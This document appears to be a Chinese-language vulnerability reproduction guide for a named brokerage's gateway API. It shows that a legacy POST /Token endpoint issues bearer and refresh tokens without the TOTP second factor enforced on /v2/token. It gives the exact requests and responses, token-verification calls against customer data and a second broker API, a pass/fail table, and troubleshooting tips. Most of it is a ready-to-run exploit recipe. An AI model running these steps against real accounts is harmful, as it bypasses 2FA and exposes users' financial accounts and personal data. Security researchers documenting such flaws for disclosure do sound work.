# IOL Gateway：旧版 POST /Token 跳过 TOTP 2FA

## 前置条件
- 一个已知口令的 gateway-api 账号（无账号可匿名 `POST /business-account/register?api-version=1` 自助开户并直接拿令牌）。
- 该账号已登记 TOTP，使 `/v2/token` 进入第二因子流程：
  - `POST /OAuth/secret-generate`（Bearer 即可，无需口令二次认证）→ `{"secret":"<BASE32>"}`
  - `POST /OAuth/secret-confirm` body `{"totp":"<6位码>"}` → `{"recovery_codes":[...]}`
  - `GET /OAuth/secret-has-active` → `{"status":true}`
- 客户端 `curl --noproxy '*' --http1.1`，限速 ≥4s/请求（本机代理会造出假 200/假 401）。

## 步骤 1：v2 端点（阻断基线）
```
POST /v2/token HTTP/1.1
Host: gateway-api.invertironline.com
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=<TEST_EMAIL>&password=<TEST_PASSWORD>
```
```
HTTP 202
{"next_step":"2FA","notification_email":null,"expiration_time":120}
```

## 步骤 2：v1 旧通道（绕过）
```
POST /Token HTTP/1.1
Host: gateway-api.invertironline.com
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=<TEST_EMAIL>&password=<TEST_PASSWORD>
```
```
HTTP 200
{"access_token":"eyJhbGciOiJSUzI1NiIsInR5cCI6ImF0K2p3dCJ9...","refresh_token":"...","expires_in":1794630810,"token_type":"Bearer"}
```
access_token 为 RS256 JWT，`iss=aud=IOLOauthServer`，`sub` 为数字账号号。

## 步骤 3：令牌可用性验证
```
GET /Customer/personal-data?api-version=1 HTTP/1.1
Host: gateway-api.invertironline.com
Authorization: Bearer <ACCESS_TOKEN>
```
→ `200 {"response":{"email":"<本人邮箱>","cuit":null,"phone_verified":false},"status":200,"messages":["Consulta exitosa."]}`

同一 token 被另一品牌券商 API 接受：
```
GET https://api.iolinversiones.com/broker/market-data/GGAL/quote?market=BCBA&term=T0
  → 无 auth: 401 {"error":{"message":"Authorization header is required","code":"UNAUTHORIZED"}}
  → 带 token: 200 prices{current,open,high,low} volume{shares}
GET https://api.iolinversiones.com/broker/accounts/AR/positions
  → 200 {"account":"AR","currency":"ARS","positions":[]}
```

## 判据
| 请求 | 期望 |
|---|---|
| POST /v2/token（正确口令，无验证码） | 202 `{"next_step":"2FA"}` |
| POST /Token（同凭据，api-version=1） | 200 + access_token/refresh_token |
| GET /Customer/personal-data（带 v1 token） | 200 且 email 与账号一致 |

本质：第二因子只在 v2 通道强制，旧通道完全未接入 MFA 校验，属"版本并存遗留旁路"。

## 失败原因
- `/Token` 404/405：`api-version=1` 缺失（该版本由网关层代理转发到 OAuth 服务器）。
- `400 invalid_grant`：口令错 / 账号未激活 / 账号被锁。
- 仍回 202：打错端点，或旧通道已补上 MFA。
- 连接异常或假 200：本机 HTTP 代理/fake-ip 未禁用（`--noproxy '*'`、`trust_env=False`）。
- 不要把 `/accounts/{AR,US}/balances` 的 500 `INTERNAL_ERROR` 当作权限拒绝——它是服务端通用错误，判令牌有效性用 `/Customer/personal-data`。